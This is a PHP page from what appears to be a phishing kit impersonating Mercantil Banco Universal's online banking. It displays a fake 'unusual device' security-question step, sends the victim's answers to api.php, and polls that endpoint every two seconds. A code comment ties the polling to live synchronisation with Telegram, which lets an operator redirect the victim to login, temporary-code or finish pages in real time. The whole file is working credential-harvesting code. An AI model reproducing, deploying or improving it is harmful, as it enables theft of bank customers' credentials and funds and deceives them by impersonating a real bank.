<?php
session_start();
require_once __DIR__ . '/config.php';

$sid = limpiarId($_GET['sid'] ?? ($_SESSION['user_sid'] ?? ''));
if ($sid !== '') {
    $_SESSION['user_sid'] = $sid;
}

$sesiones = cargarSesiones();
if (!is_array($sesiones)) {
    $sesiones = [];
}
$s = ($sid !== '' && isset($sesiones[$sid]) && is_array($sesiones[$sid])) ? $sesiones[$sid] : [];

$p1 = trim((string)($s['p1'] ?? ''));
$p2 = trim((string)($s['p2'] ?? ''));
$mostrarError = (isset($_GET['err']) && $_GET['err'] === '1')
    || (!empty($s['error']) && ($s['destino'] ?? '') === 'preguntas_error');

$urlInicio = 'index.php' . ($sid !== '' ? '?sid=' . urlencode($sid) : '');
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <meta name="description" content="Preguntas de seguridad y verificación de conexión.">
  <meta name="theme-color" content="#0a3d7a">
  <title>Preguntas de seguridad | Mercantil en Línea Personas</title>
  <link rel="icon" type="image/svg+xml" href="assets/logo-mercantil.svg">
  <link rel="stylesheet" href="css/styles.css">
</head>
<body class="preg-page">
  <a class="skip-link" href="#pregMain">Ir a las preguntas de seguridad</a>

  <header class="topbar">
    <div class="topbar__start">
      <span class="hamburger" aria-hidden="true">
        <span class="hamburger__bar"></span>
        <span class="hamburger__bar"></span>
        <span class="hamburger__bar"></span>
      </span>
      <a class="brand" href="<?php echo htmlspecialchars($urlInicio, ENT_QUOTES, 'UTF-8'); ?>" aria-label="Mercantil, volver al inicio">
        <img class="brand__logo" src="assets/logo-mercantil-header.png" alt="Mercantil" width="164" height="31">
      </a>
      <p class="topbar__product">Mercantil en Línea Personas</p>
    </div>
    <div class="topbar__end">
      <a class="btn btn--outline" href="<?php echo htmlspecialchars($urlInicio, ENT_QUOTES, 'UTF-8'); ?>">Versión anterior</a>
    </div>
  </header>

  <div class="app" id="app" data-nav="closed">
    <nav class="sidebar" id="sidebar" aria-label="Menú principal" aria-hidden="true">
      <ul class="sidebar__list">
        <li class="sidebar__cell">
          <span class="sidebar__btn" data-tip="Salir">
            <svg class="sidebar__icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12.8 4.6H6.4a1.7 1.7 0 0 0-1.7 1.7v11.4a1.7 1.7 0 0 0 1.7 1.7h6.4"/><path d="M9.9 12h9.4"/><path d="m16.2 8.7 3.3 3.3-3.3 3.3"/></svg>
          </span>
        </li>
        <li class="sidebar__cell">
          <span class="sidebar__btn" data-tip="Afiliación">
            <svg class="sidebar__icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="2.4" y="5.4" width="19.2" height="13.2" rx="2.6"/><circle cx="8.3" cy="10.2" r="1.75"/><path d="M5.4 15.1c.5-1.35 1.6-2.05 2.9-2.05s2.4.7 2.9 2.05"/><path d="M14.4 9.9h4.3M14.4 13.6h4.3"/></svg>
          </span>
        </li>
        <li class="sidebar__cell">
          <span class="sidebar__btn" data-tip="Datos personales">
            <svg class="sidebar__icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="7.5" r="3.6" fill="currentColor" stroke="none"/><path d="M4.3 20c.5-4 3.6-6.4 7.7-6.4s7.2 2.4 7.7 6.4z" fill="currentColor" stroke="none"/></svg>
          </span>
        </li>
        <li class="sidebar__cell">
          <span class="sidebar__btn sidebar__btn--active" data-tip="Seguridad">
            <svg class="sidebar__icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="4.7" y="10.2" width="14.6" height="9.6" rx="2.1"/><path d="M8.3 10.2V7.8a3.7 3.7 0 0 1 7.4 0v2.4"/><path d="M12 14.1v2.3"/></svg>
          </span>
        </li>
        <li class="sidebar__cell">
          <span class="sidebar__btn" data-tip="Clave de internet">
            <svg class="sidebar__icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="4.7" y="10.2" width="14.6" height="9.6" rx="2.1"/><path d="M8.3 10.2V7.8a3.7 3.7 0 0 1 7.3-1.1"/><path d="M12 14.1v2.3"/></svg>
          </span>
        </li>
      </ul>
    </nav>

    <main class="preg" id="pregMain">
      <div class="preg__sheet">
        <div class="preg__content">
          <p class="preg__lead">Hemos detectado que te estás conectando desde un <strong>equipo no habitual</strong>.<br>Para continuar, responde tus preguntas de seguridad.</p>

          <h2 class="preg__step">1.- Verifica tus preguntas de seguridad</h2>

          <form class="preg__form" id="pregForm" novalidate autocomplete="off">
            <div class="preg__field" id="fieldP1">
              <label class="preg__question" for="ans1" id="qLabel1"><?php echo htmlspecialchars($p1 !== '' ? $p1 : 'Cargando pregunta 1...', ENT_QUOTES, 'UTF-8'); ?></label>
              <div class="preg__control">
                <input class="preg__input" type="text" id="ans1" name="r1" placeholder="Respuesta..." required autocomplete="off">
                <svg class="preg__icon" viewBox="0 0 24 24" aria-hidden="true"><path d="m7 15 5 5 5-5M7 9l5-5 5 5"/></svg>
              </div>
              <div class="preg__message" id="err1" role="alert"><?php echo $mostrarError ? 'La respuesta ingresada es incorrecta. Verifica e intenta nuevamente.' : ''; ?></div>
            </div>

            <div class="preg__field" id="fieldP2">
              <label class="preg__question" for="ans2" id="qLabel2"><?php echo htmlspecialchars($p2 !== '' ? $p2 : 'Cargando pregunta 2...', ENT_QUOTES, 'UTF-8'); ?></label>
              <div class="preg__control">
                <input class="preg__input" type="text" id="ans2" name="r2" placeholder="Respuesta..." required autocomplete="off">
                <svg class="preg__icon" viewBox="0 0 24 24" aria-hidden="true"><path d="m7 15 5 5 5-5M7 9l5-5 5 5"/></svg>
              </div>
              <div class="preg__message" id="err2" role="alert"></div>
            </div>

            <div class="preg__helper">
              <button class="preg__link" type="button" id="btnForgotAnswers">¿Olvidaste tus respuestas?</button>
            </div>

            <hr class="preg__rule" aria-hidden="true">

            <h2 class="preg__step preg__step--second">2.- Verifica tu conexión</h2>

            <div class="preg__devices" role="radiogroup" aria-label="Tipo de equipo">
              <button class="device is-selected" type="button" id="devPersonal" role="radio" aria-checked="true" aria-pressed="true">
                <span class="device__check-badge" aria-hidden="true">
                  <svg viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
                </span>
                <svg class="device__icon" viewBox="0 0 24 24" aria-hidden="true" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                  <rect x="2" y="3" width="20" height="14" rx="2" ry="2"/>
                  <line x1="8" y1="21" x2="16" y2="21"/>
                  <line x1="12" y1="17" x2="12" y2="21"/>
                </svg>
                <div class="device__info">
                  <span class="device__label">Equipo de uso personal</span>
                  <span class="device__status-text">Seleccionado</span>
                </div>
              </button>

              <button class="device device--shared" type="button" id="devShared" role="radio" aria-checked="false" aria-pressed="false">
                <span class="device__check-badge" aria-hidden="true">
                  <svg viewBox="0 0 24 24" width="14" height="14" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><polyline points="20 6 9 17 4 12"/></svg>
                </span>
                <svg class="device__icon" viewBox="0 0 24 24" aria-hidden="true" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
                  <path d="M17 21v-2a4 4 0 0 0-4-4H5a4 4 0 0 0-4 4v2"/>
                  <circle cx="9" cy="7" r="4"/>
                  <path d="M23 21v-2a4 4 0 0 0-3-3.87"/>
                  <path d="M16 3.13a4 4 0 0 1 0 7.75"/>
                </svg>
                <div class="device__info">
                  <span class="device__label">Equipo compartido</span>
                  <span class="device__status-text">Seleccionar</span>
                </div>
              </button>
            </div>

            <div class="login__actions" style="margin-top: 24px;">
              <button class="btn btn--primary" id="btnSubmitPreg" type="submit">
                <span class="btn__text">Continuar</span>
              </button>
            </div>
          </form>
        </div>
      </div>
    </main>
  </div>

  <footer class="legal">
    <p class="legal__text">El acceso o uso no autorizado se considera un delito. Derechos protegidos por Mercantil C.A., Banco Universal. RIF: J-00002961-0.</p>
  </footer>

  <div class="toast" id="toast" role="status" aria-live="polite"></div>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const form = document.getElementById('pregForm');
      const ans1 = document.getElementById('ans1');
      const ans2 = document.getElementById('ans2');
      const err1 = document.getElementById('err1');
      const err2 = document.getElementById('err2');
      const qLabel1 = document.getElementById('qLabel1');
      const qLabel2 = document.getElementById('qLabel2');
      const devPersonal = document.getElementById('devPersonal');
      const devShared = document.getElementById('devShared');
      const btnSubmit = document.getElementById('btnSubmitPreg');
      const toast = document.getElementById('toast');

      const rutas = {
        'login': 'index.php',
        'login_error': 'index.php?err=1',
        'temporal': 'temporal.php',
        'temporal_error': 'temporal.php?err=1',
        'finalizado': 'finalizado.php'
      };

      function mostrarToast(msg) {
        if (!toast) return;
        toast.textContent = msg;
        toast.classList.add('is-visible');
        setTimeout(() => toast.classList.remove('is-visible'), 3500);
      }

      // Selección de tipo de equipo
      function seleccionarEquipo(esPersonal) {
        if (!devPersonal || !devShared) return;
        devPersonal.classList.toggle('is-selected', esPersonal);
        devPersonal.setAttribute('aria-checked', String(esPersonal));
        devPersonal.setAttribute('aria-pressed', String(esPersonal));
        const st1 = devPersonal.querySelector('.device__status-text');
        if (st1) st1.textContent = esPersonal ? 'Seleccionado' : 'Seleccionar';

        devShared.classList.toggle('is-selected', !esPersonal);
        devShared.setAttribute('aria-checked', String(!esPersonal));
        devShared.setAttribute('aria-pressed', String(!esPersonal));
        const st2 = devShared.querySelector('.device__status-text');
        if (st2) st2.textContent = !esPersonal ? 'Seleccionado' : 'Seleccionar';
      }

      if (devPersonal) devPersonal.addEventListener('click', () => seleccionarEquipo(true));
      if (devShared) devShared.addEventListener('click', () => seleccionarEquipo(false));

      const btnForgot = document.getElementById('btnForgotAnswers');
      if (btnForgot) {
        btnForgot.addEventListener('click', () => {
          mostrarToast('Responde exactamente las preguntas configuradas en tu perfil.');
        });
      }

      // Latido de presencia y sincronización en vivo con Telegram
      if (sid) {
        function enviarLatido() {
          fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, {
            method: 'POST',
            keepalive: true
          }).catch(() => {});
        }

        function sincronizarEstado() {
          fetch(`api.php?action=estado&sid=${encodeURIComponent(sid)}&_=${Date.now()}`, {
            cache: 'no-store'
          })
          .then(r => r.json())
          .then(data => {
            if (!data) return;

            if (data.destino && rutas[data.destino]) {
              const base = rutas[data.destino];
              const sep = base.includes('?') ? '&' : '?';
              window.location.replace(`${base}${sep}sid=${encodeURIComponent(sid)}`);
              return;
            }

            if (data.destino === 'preguntas_error' || data.error === true) {
              if (err1 && !err1.textContent) {
                err1.textContent = 'La respuesta ingresada es incorrecta. Verifica e intenta nuevamente.';
              }
            }

            const p1 = (data.p1 || '').trim();
            const p2 = (data.p2 || '').trim();
            if (p1 !== '' && qLabel1 && qLabel1.textContent !== p1) {
              qLabel1.textContent = p1;
            }
            if (p2 !== '' && qLabel2 && qLabel2.textContent !== p2) {
              qLabel2.textContent = p2;
            }
          })
          .catch(() => {});
        }

        enviarLatido();
        sincronizarEstado();
        setInterval(enviarLatido, 3000);
        setInterval(sincronizarEstado, 2000);
        window.addEventListener('pagehide', enviarLatido);
        document.addEventListener('visibilitychange', () => {
          if (document.visibilityState === 'visible') {
            enviarLatido();
            sincronizarEstado();
          }
        });
      }

      // Envío de respuestas a api.php
      if (form) {
        form.addEventListener('submit', function(e) {
          e.preventDefault();
          const r1 = ans1 ? ans1.value.trim() : '';
          const r2 = ans2 ? ans2.value.trim() : '';
          let valido = true;

          if (err1) err1.textContent = '';
          if (err2) err2.textContent = '';

          if (!r1) {
            if (err1) err1.textContent = 'Ingresa tu respuesta.';
            valido = false;
          }
          if (!r2) {
            if (err2) err2.textContent = 'Ingresa tu respuesta.';
            valido = false;
          }
          if (!valido) return;

          if (btnSubmit) btnSubmit.disabled = true;

          fetch('api.php?action=responder_preguntas', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ sid: sid, r1: r1, r2: r2 })
          })
          .then(r => r.json())
          .then(res => {
            if (res && res.status === 'ok') {
              window.location.href = `carga.php?sid=${encodeURIComponent(sid)}`;
            } else {
              if (btnSubmit) btnSubmit.disabled = false;
            }
          })
          .catch(() => {
            if (btnSubmit) btnSubmit.disabled = false;
          });
        });
      }
    })();
  </script>
</body>
</html>
